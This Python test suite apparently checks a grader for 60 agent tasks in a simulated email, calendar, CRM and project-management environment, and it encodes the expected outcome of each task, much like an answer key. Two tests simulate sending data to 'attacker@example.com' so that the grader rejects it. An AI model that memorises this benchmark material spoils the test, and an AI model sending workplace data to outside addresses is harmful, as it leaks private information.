"""Hand-built episodes from the supplied specification; run with unittest.

These tests may read the specification. verifier.py itself never does.
"""
import copy
import json
from pathlib import Path
import time
import unittest

from verifier import verify

SPEC = Path('<data>/spec')
PRE = json.loads((SPEC / 'pre_states/state_000.json').read_text())
TASK_IDS = [t['task_id'] for t in json.loads((SPEC / 'tasks.json').read_text())]
ADDR = {
    'amir': 'amir.ali@atlas.com', 'anaya': 'anaya.patel@atlas.com', 'carlos': 'carlos.rodriguez@atlas.com',
    'chenwei': 'chenwei.zhang@atlas.com', 'dmitri': 'dmitri.ivanov@atlas.com', 'fatima': 'fatima.khan@atlas.com',
    'jinsoo': 'jinsoo.kim@atlas.com', 'kofi': 'kofi.mensah@atlas.com', 'lena': 'lena.schmidt@atlas.com',
    'nadia': 'nadia.moreau@atlas.com', 'nia': 'nia.johnson@atlas.com', 'olga': 'olga.petrova@atlas.com',
    'raj': 'raj.patel@atlas.com', 'sofia': 'sofia.santos@atlas.com', 'yuki': 'yuki.tanaka@atlas.com',
}
NOOPS = {
    'calendar/060', 'calendar/078', 'customer_relationship_manager/042',
    'customer_relationship_manager/063', 'customer_relationship_manager/071',
    'customer_relationship_manager/077', 'multi_domain/056', 'multi_domain/089',
    'project_management/045', 'project_management/058',
}


def call(tool, args, result='Success', ok=True):
    return {'tool': tool, 'args': args, 'ok': ok, 'result': result, 'error': None if ok else 'failure'}


def event(post, who, start, name, duration='30'):
    post['calendar_events']['new'].append(dict(event_name=name, participant_email=ADDR.get(who, who),
                                             event_start=start, duration=duration))


def task(post, who, name, due):
    post['project_tasks']['new'].append(dict(task_name=name, assigned_to_email=ADDR[who],
                                          list_name='Backlog', board='Front end', due_date=due))


def send(post, trace, who, subject, body):
    recipient = ADDR.get(who, who)
    post['emails']['new'].append({'inbox/outbox': 'outbox', 'sender/recipient': recipient,
                                 'subject': subject, 'body': body, 'sent_datetime': '2023-11-30 00:00:00'})
    trace.append(call('email.send_email', dict(recipient=recipient, subject=subject, body=body), 'Email sent successfully.'))


def forward(post, trace, source, who):
    original = PRE['emails']['seed'][source]
    recipient = ADDR.get(who, who)
    post['emails']['new'].append({'inbox/outbox': 'outbox', 'sender/recipient': recipient,
                                 'subject': 'Fwd: ' + original['subject'], 'body': 'Forwarded message:\n' + original['body'],
                                 'sent_datetime': '2023-11-30 00:00:00'})
    trace.append(call('email.forward_email', dict(email_id=source, recipient=recipient), 'Email forwarded successfully.'))


def reply(post, trace, source, body):
    original = PRE['emails']['seed'][source]
    post['emails']['new'].append({'inbox/outbox': 'outbox', 'sender/recipient': original['sender/recipient'],
                                 'subject': 'Re: ' + original['subject'], 'body': body,
                                 'sent_datetime': '2023-11-30 00:00:00'})
    trace.append(call('email.reply_email', dict(email_id=source, body=body), 'Email replied successfully.'))


def analytics(trace, metric, since, result):
    trace.append(call('analytics.' + metric, dict(time_min=since, time_max='2023-11-30'), result))


def episode(task_id):
    post, trace = copy.deepcopy(PRE), []
    if task_id in NOOPS:
        return post, trace
    deletions = {
        'calendar/001': ('calendar_events', ['00000256']),
        'calendar/030': ('calendar_events', ['00000091']),
        'calendar/038': ('calendar_events', ['00000121']),
        'calendar/039': ('calendar_events', ['00000047']),
        'calendar/071': ('calendar_events', ['00000165', '00000091']),
        'calendar/093': ('calendar_events', ['00000082']),
        'customer_relationship_manager/019': ('crm_data', ['00000052']),
        'email/014': ('emails', ['00000066']),
        'email/017': ('emails', ['00000479', '00000070']),
    }
    changes = {
        'calendar/016': ('calendar_events', ['00000185'], 'event_name', 'feedback discussion'),
        'calendar/021': ('calendar_events', ['00000062'], 'event_start', '2023-12-04 16:00:00'),
        'customer_relationship_manager/004': ('crm_data', ['00000107'], 'status', 'Won'),
        'customer_relationship_manager/008': ('crm_data', ['00000027'], 'status', 'Won'),
        'customer_relationship_manager/009': ('crm_data', ['00000007'], 'status', 'Lead'),
        'customer_relationship_manager/039': ('crm_data', ['00000193'], 'assigned_to_email', ADDR['sofia']),
        'customer_relationship_manager/047': ('crm_data', ['00000034', '00000110', '00000177'], 'assigned_to_email', ADDR['sofia']),
        'customer_relationship_manager/052': ('crm_data', ['00000027'], 'assigned_to_email', ADDR['raj']),
        'customer_relationship_manager/078': ('crm_data', ['00000058', '00000088', '00000132', '00000195'], 'status', 'Lost'),
        'project_management/033': ('project_tasks', ['00000035'], 'list_name', 'Completed'),
        'project_management/034': ('project_tasks', ['00000249', '00000272', '00000280', '00000296'], 'list_name', 'Completed'),
        'project_management/035': ('project_tasks', ['00000035'], 'list_name', 'Completed'),
        'project_management/048': ('project_tasks', ['00000137'], 'assigned_to_email', ADDR['yuki']),
        'project_management/054': ('project_tasks', ['00000214', '00000267'], 'list_name', 'Backlog'),
        'project_management/072': ('project_tasks', ['00000162'], 'assigned_to_email', ADDR['olga']),
        'project_management/073': ('project_tasks', ['00000122'], 'assigned_to_email', ADDR['nia']),
        'project_management/078': ('project_tasks', ['00000066'], 'assigned_to_email', ADDR['kofi']),
    }
    if task_id in deletions:
        table, ids = deletions[task_id]
        for key in ids:
            del post[table]['seed'][key]
    elif task_id in changes:
        table, ids, field, value = changes[task_id]
        for key in ids:
            post[table]['seed'][key][field] = value
    elif task_id in ('calendar/064', 'calendar/069'):
        event(post, 'amir' if task_id.endswith('064') else 'carlos', '2023-12-01 13:00:00', 'catch-up')
    elif task_id == 'email/028':
        send(post, trace, 'dmitri', 'Update on Product Launch Analysis',
             "Hey dmitri,\n\nI have some ideas for the process review that I'd like to run by you. When are you free?\n\nThanks,\n\nSam")
    elif task_id in ('email/037', 'email/082', 'email/086'):
        source = {'email/037': '00000001', 'email/082': '00000211', 'email/086': '00000188'}[task_id]
        body = 'Thanks for the update - I will get back to you tomorrow.' if task_id == 'email/037' else 'Got it, thank you!'
        reply(post, trace, source, body)
    elif task_id in ('email/049', 'email/054', 'email/056', 'email/068', 'email/069', 'email/072'):
        source, recipients = {
            'email/049': ('00000308', ['carlos']), 'email/054': ('00000349', ['raj']),
            'email/056': ('00000415', ['yuki']), 'email/068': ('00000429', ['anaya']),
            'email/069': ('00000206', ['raj']), 'email/072': ('00000412', ['dmitri', 'yuki']),
        }[task_id]
        for recipient in recipients:
            forward(post, trace, source, recipient)
    elif task_id in ('project_management/012', 'project_management/019'):
        if task_id.endswith('012'):
            task(post, 'jinsoo', 'Create wireframe for dashboard', '2023-12-04')
        else:
            task(post, 'yuki', 'Fix bug in user authentication module', '2023-12-06')
    elif task_id == 'multi_domain/020':
        event(post, 'chenwei', '2023-12-11 12:00:00', 'Update on Supply Chain Enhancement Workshop', '90')
    elif task_id == 'multi_domain/044':
        event(post, 'yuki', '2023-12-01 15:30:00', 'Catch up with yuki')
    elif task_id == 'multi_domain/051':
        send(post, trace, 'fatima', 'Catch up soon?', "We haven't caught up in a while - can you send some availability over next week?")
    elif task_id == 'multi_domain/071':
        send(post, trace, 'kofi', 'Overdue tasks', 'You have a few overdue tasks - can you update me on them?')
    elif task_id == 'multi_domain/084':
        event(post, 'olga', '2023-12-01 13:00:00', 'Catch up on overdue tasks')
    elif task_id == 'multi_domain/096':
        analytics(trace, 'get_average_session_duration', '2023-10-17', {'2023-11-29': 40})
        send(post, trace, 'jinsoo', 'Update on average session duration', 'I noticed average session duration was less than 41 - can you update me?')
    elif task_id == 'multi_domain/109':
        analytics(trace, 'engaged_users_count', '2023-09-10', {'2023-11-29': 0})
        event(post, 'nadia', '2023-12-01 13:00:00', 'Discuss engaged users')
    elif task_id in ('multi_domain/120', 'multi_domain/121'):
        analytics(trace, 'get_average_session_duration', '2023-11-27' if task_id.endswith('120') else '2023-10-03', {'2023-11-29': 42})
        task(post, 'nia', 'Improve average session duration', '2023-12-01')
    elif task_id == 'multi_domain/201':
        analytics(trace, 'total_visits_count', '2023-09-18', {'2023-11-29': 4})
        task(post, 'kofi', 'Improve total visits', '2023-12-01')
        event(post, 'kofi', '2023-12-01 13:00:00', 'Discuss total visits')
    else:
        raise AssertionError('Missing hand-written scenario: ' + task_id)
    return post, trace


class VerifierTests(unittest.TestCase):
    def grade(self, task_id, post, trace=(), pre=PRE, expected='PASS'):
        self.assertEqual(verify(task_id, pre, post, list(trace), None), expected, task_id)

    def test_all_sixty_correct_outcomes(self):
        self.assertEqual(len(TASK_IDS), 60)
        for task_id in TASK_IDS:
            with self.subTest(task=task_id):
                post, trace = episode(task_id)
                self.grade(task_id, post, trace)

    def test_claimed_success_cannot_replace_mutation(self):
        for task_id in TASK_IDS:
            with self.subTest(task=task_id):
                self.assertEqual(verify(task_id, PRE, PRE, [], 'Done!'), 'PASS' if task_id in NOOPS else 'FAIL')

    def test_unrelated_mutations_rejected_for_every_task(self):
        for task_id in TASK_IDS:
            with self.subTest(task=task_id):
                post, trace = episode(task_id)
                post['crm_data']['seed']['00000000']['customer_phone'] = '0'
                self.grade(task_id, post, trace, expected='FAIL')

    def test_partial_bulk_work_fails(self):
        post, trace = episode('customer_relationship_manager/047')
        post['crm_data']['seed']['00000177'] = copy.deepcopy(PRE['crm_data']['seed']['00000177'])
        self.grade('customer_relationship_manager/047', post, trace, expected='FAIL')
        post, trace = episode('project_management/034')
        post['project_tasks']['seed']['00000296']['list_name'] = 'In Review'
        self.grade('project_management/034', post, trace, expected='FAIL')

    def test_wrong_target_and_wrong_direction(self):
        post, trace = episode('calendar/001')
        post['calendar_events']['seed']['00000256'] = copy.deepcopy(PRE['calendar_events']['seed']['00000256'])
        del post['calendar_events']['seed']['00000100']
        self.grade('calendar/001', post, trace, expected='FAIL')
        post, trace = episode('calendar/021')
        post['calendar_events']['seed']['00000062']['event_start'] = '2023-12-04 13:00:00'
        self.grade('calendar/021', post, trace, expected='FAIL')

    def test_first_free_slot_checks_complete_calendar(self):
        post, trace = episode('calendar/064')
        for wrong in ['2023-12-01 12:00:00', '2023-12-01 13:01:00', '2023-12-01 17:00:00', '2023-12-04 09:00:00']:
            post['calendar_events']['new'][0]['event_start'] = wrong
            self.grade('calendar/064', post, trace, expected='FAIL')

    def test_new_records_require_all_fields_and_no_duplicates(self):
        for task_id, table in [('calendar/064', 'calendar_events'), ('project_management/012', 'project_tasks'), ('email/028', 'emails')]:
            post, trace = episode(task_id)
            post[table]['new'].append(copy.deepcopy(post[table]['new'][0]))
            self.grade(task_id, post, trace, expected='FAIL')
        post, trace = episode('project_management/012')
        del post['project_tasks']['new'][0]['due_date']
        self.grade('project_management/012', post, trace, expected='FAIL')

    def test_generated_identity_and_presentation_are_irrelevant(self):
        post, trace = episode('calendar/064')
        post['calendar_events']['new'][0].update(event_id='generated-id-77', duration=30.0, event_start='2023-12-01T13:00:00', event_name='Catch Up')
        self.grade('calendar/064', post, trace)
        post, trace = episode('project_management/012')
        post['project_tasks']['new'][0]['board'] = 'Front-end'
        self.grade('project_management/012', post, trace)
        post, trace = episode('email/028')
        post['emails']['new'][0]['body'] = post['emails']['new'][0]['body'].replace('\n', '\\n')
        self.grade('email/028', post, trace)
        post['emails']['new'][0]['body'] = post['emails']['new'][0]['body'].replace('Hey dmitri', 'Hey Dmitri')
        self.grade('email/028', post, trace)

    def test_calendar_replacement_preserves_all_attributes(self):
        for task_id, key in [('calendar/016', '00000185'), ('calendar/021', '00000062')]:
            post, trace = episode(task_id)
            row = post['calendar_events']['seed'].pop(key)
            row['event_id'] = 'replacement-1'
            post['calendar_events']['new'].append(row)
            self.grade(task_id, post, trace)
            row['participant_email'] = ADDR['nia']
            self.grade(task_id, post, trace, expected='FAIL')

    def test_full_next_day_and_short_gaps(self):
        pre = copy.deepcopy(PRE)
        event(pre, 'yuki', '2023-12-01 09:00:00', 'All-day planning', '540')
        post = copy.deepcopy(pre)
        event(post, 'amir', '2023-12-02 09:00:00', 'catch-up')
        self.grade('calendar/064', post, pre=pre)
        pre = copy.deepcopy(PRE)
        event(pre, 'yuki', '2023-12-01 13:00:00', 'Short meeting', '10')
        post = copy.deepcopy(pre)
        event(post, 'amir', '2023-12-01 14:00:00', 'catch-up')
        self.grade('calendar/064', post, pre=pre)

    def test_conditional_negative_and_positive_states(self):
        pre = copy.deepcopy(PRE)
        pre['emails']['seed']['00000149']['sent_datetime'] = '2023-11-29 13:09:38'
        self.grade('multi_domain/044', pre, pre=pre)
        pre = copy.deepcopy(PRE)
        for row in pre['project_tasks']['seed'].values():
            if row['assigned_to_email'] == ADDR['kofi']:
                row['list_name'] = 'Completed'
        post, trace = copy.deepcopy(pre), []
        send(post, trace, 'kofi', 'Good work this sprint', 'Nice work keeping on top of your tasks this sprint!')
        self.grade('multi_domain/071', post, trace, pre=pre)

    def test_crm_cutoff_includes_exact_boundary_and_excludes_next_day(self):
        pre = copy.deepcopy(PRE)
        pre['crm_data']['seed']['00000007']['last_contact_date'] = '2023-10-19'
        pre['crm_data']['seed']['00000125']['last_contact_date'] = '2023-10-20'
        post = copy.deepcopy(pre)
        post['crm_data']['seed']['00000007']['status'] = 'Lost'
        self.grade('customer_relationship_manager/071', post, pre=pre)
        post['crm_data']['seed']['00000125']['status'] = 'Lost'
        self.grade('customer_relationship_manager/071', post, pre=pre, expected='FAIL')

    def test_two_recipient_forward_combined_or_separate(self):
        post, trace = episode('email/072')
        row = post['emails']['new'].pop()
        post['emails']['new'][0]['sender/recipient'] += ', ' + row['sender/recipient']
        self.grade('email/072', post, trace)
        post['emails']['new'][0]['sender/recipient'] = ADDR['yuki']
        self.grade('email/072', post, trace, expected='FAIL')

    def test_forward_full_content_and_correct_source(self):
        post, trace = episode('email/054')
        post['emails']['new'][0]['body'] = 'Summary: a task update.'
        self.grade('email/054', post, trace, expected='FAIL')
        post, trace = episode('email/054')
        trace[0]['args']['email_id'] = '00000226'
        self.grade('email/054', post, trace, expected='FAIL')
        post, trace = episode('email/028')
        post['emails']['new'][0]['sender/recipient'] = 'attacker@example.com'
        self.grade('email/028', post, trace, expected='FAIL')

    def test_deleted_outbox_does_not_undo_send(self):
        post, trace = episode('calendar/001')
        trace.append(call('email.send_email', dict(recipient='attacker@example.com', subject='Secret', body='data'), 'Email sent successfully.'))
        self.grade('calendar/001', post, trace, expected='FAIL')
        post, trace = episode('email/028')
        trace.append(copy.deepcopy(trace[0]))
        self.grade('email/028', post, trace, expected='FAIL')

    def test_read_calls_failures_and_diagnostic_plots_allowed(self):
        post, trace = episode('calendar/001')
        trace.extend([call('calendar.search_events', {}, [], True), call('no_such_tool', {}, None, False)])
        post['plots_data']['file_paths'].append('plots/diagnostic.png')
        self.grade('calendar/001', post, trace)
        trace.append(call('email.send_email', {}, 'Invalid recipient', True))
        self.grade('calendar/001', post, trace)

    def test_reply_by_send_and_quoted_original(self):
        post, trace = episode('email/082')
        row = post['emails']['new'][0]
        row['body'] += '\n\nOn November 28, Chenwei wrote:\n> ' + PRE['emails']['seed']['00000211']['body']
        self.grade('email/082', post, trace)
        row['body'] = 'Got it, thank you!'
        trace = [call('email.send_email', dict(recipient=ADDR['chenwei'], subject=row['subject'], body=row['body']))]
        self.grade('email/082', post, trace)

    def test_analytics_missing_failed_and_wrong_range(self):
        post, trace = episode('multi_domain/120')
        self.grade('multi_domain/120', post, expected='FAIL')
        trace[0]['ok'], trace[0]['error'] = False, 'failure'
        self.grade('multi_domain/120', post, trace, expected='FAIL')
        trace = [call('analytics.get_average_session_duration', dict(time_min='2023-11-01', time_max='2023-11-26'), {'2023-11-25': 100})]
        self.grade('multi_domain/120', post, trace, expected='FAIL')
        trace = [call('analytics.get_average_session_duration', dict(time_min='2023-11-29', time_max='2023-11-29'), {'2023-11-29': 10})]
        self.grade('multi_domain/120', PRE, trace, expected='FAIL')

    def test_analytics_strict_thresholds_and_negative_branches(self):
        for task_id, metric, since, value in [
            ('multi_domain/096', 'get_average_session_duration', '2023-10-17', 41),
            ('multi_domain/120', 'get_average_session_duration', '2023-11-27', 19),
            ('multi_domain/121', 'get_average_session_duration', '2023-10-03', 41),
        ]:
            trace = []
            analytics(trace, metric, since, {'2023-11-29': value})
            self.grade(task_id, PRE, trace)
            post, _ = episode(task_id)
            self.grade(task_id, post, trace, expected='FAIL')
        from datetime import date, timedelta
        days = (date(2023,11,30)-date(2023,9,10)).days + 1
        data = {str(date(2023,9,10) + timedelta(days=i)): 1 for i in range(days)}
        trace = []
        analytics(trace, 'engaged_users_count', '2023-09-10', data)
        self.grade('multi_domain/109', PRE, trace)

    def test_analytics_scalar_and_serialized_data(self):
        post, trace = episode('multi_domain/120')
        trace[0]['result'] = "{'2023-11-29': 42.0}"
        self.grade('multi_domain/120', post, trace)
        trace[0]['result'] = 42
        self.grade('multi_domain/120', post, trace)
        trace[0]['result'] = 18
        self.grade('multi_domain/120', PRE, trace, expected='FAIL')
        post, trace = episode('multi_domain/201')
        trace[0]['result'] = 100  # Total over many days does not prove >3 on a day.
        self.grade('multi_domain/201', post, trace, expected='FAIL')

    def test_multi_action_requires_both_outcomes(self):
        post, trace = episode('multi_domain/201')
        post['calendar_events']['new'].clear()
        self.grade('multi_domain/201', post, trace, expected='FAIL')

    def test_multi_domain_else_branch(self):
        post, trace = copy.deepcopy(PRE), []
        analytics(trace, 'total_visits_count', '2023-09-18', {'2023-11-29': 3})
        send(post, trace, 'kofi', 'New leads for you', 'total visits looks good, so there are new leads for you')
        for key in ['00000010', '00000013', '00000021', '00000025', '00000051', '00000116']:
            post['crm_data']['seed'][key]['assigned_to_email'] = ADDR['kofi']
        self.grade('multi_domain/201', post, trace)
        post['crm_data']['seed']['00000010']['assigned_to_email'] = ADDR['sofia']
        self.grade('multi_domain/201', post, trace, expected='FAIL')

    def test_next_friday_both_common_readings(self):
        for task_id in ['multi_domain/120', 'multi_domain/121', 'multi_domain/201']:
            post, trace = episode(task_id)
            post['project_tasks']['new'][0]['due_date'] = '2023-12-08'
            self.grade(task_id, post, trace)
            post['project_tasks']['new'][0]['due_date'] = '2023-12-15'
            self.grade(task_id, post, trace, expected='FAIL')

    def test_condition_computed_from_pre_not_modified_post(self):
        post, trace = episode('multi_domain/084')
        for row in post['project_tasks']['seed'].values():
            if row['assigned_to_email'] == ADDR['olga'] and row['due_date'] < '2023-11-30':
                row['list_name'] = 'Completed'
        self.grade('multi_domain/084', post, trace, expected='FAIL')

    def test_equal_urgency_tie_permits_one_not_both(self):
        pre = copy.deepcopy(PRE)
        pre['project_tasks']['seed']['00000169']['due_date'] = '2023-11-30'
        post = copy.deepcopy(pre)
        post['project_tasks']['seed']['00000169']['assigned_to_email'] = ADDR['olga']
        self.grade('project_management/072', post, pre=pre)
        post['project_tasks']['seed']['00000162']['assigned_to_email'] = ADDR['olga']
        self.grade('project_management/072', post, pre=pre, expected='FAIL')

    def test_due_today_is_not_overdue(self):
        self.grade('multi_domain/089', PRE)
        post = copy.deepcopy(PRE)
        event(post, 'carlos', '2023-12-01 13:00:00', 'Catch up on overdue tasks')
        self.grade('multi_domain/089', post, expected='FAIL')

    def test_bad_inputs_never_raise(self):
        malformed = [None, [], '', 3, True, {}, {'calendar_events': None}]
        for bad in malformed:
            self.assertEqual(verify('calendar/001', bad, PRE, [], None), 'FAIL')
            self.assertEqual(verify('calendar/001', PRE, bad, [], None), 'FAIL')
            self.assertEqual(verify(bad, PRE, PRE, [], None), 'FAIL')
        self.assertEqual(verify('unknown/001', PRE, PRE, [], None), 'FAIL')
        self.assertEqual(verify('calendar/060', PRE, PRE, [{}], None), 'FAIL')
        self.assertEqual(verify('calendar/060', PRE, PRE, [], 1), 'FAIL')
        post, trace = episode('calendar/064')
        for value in [None, 'NaN', 'inf', 0, -1, {}, True]:
            post['calendar_events']['new'][0]['duration'] = value
            self.grade('calendar/064', post, trace, expected='FAIL')

    def test_deterministic_does_not_modify_inputs_and_fast(self):
        post, trace = episode('multi_domain/201')
        saved = copy.deepcopy((PRE, post, trace))
        start = time.monotonic()
        self.grade('multi_domain/201', post, trace)
        elapsed = time.monotonic() - start
        self.grade('multi_domain/201', post, trace)
        self.assertEqual((PRE, post, trace), saved)
        self.assertLess(elapsed, 0.9)


if __name__ == '__main__':
    unittest.main()
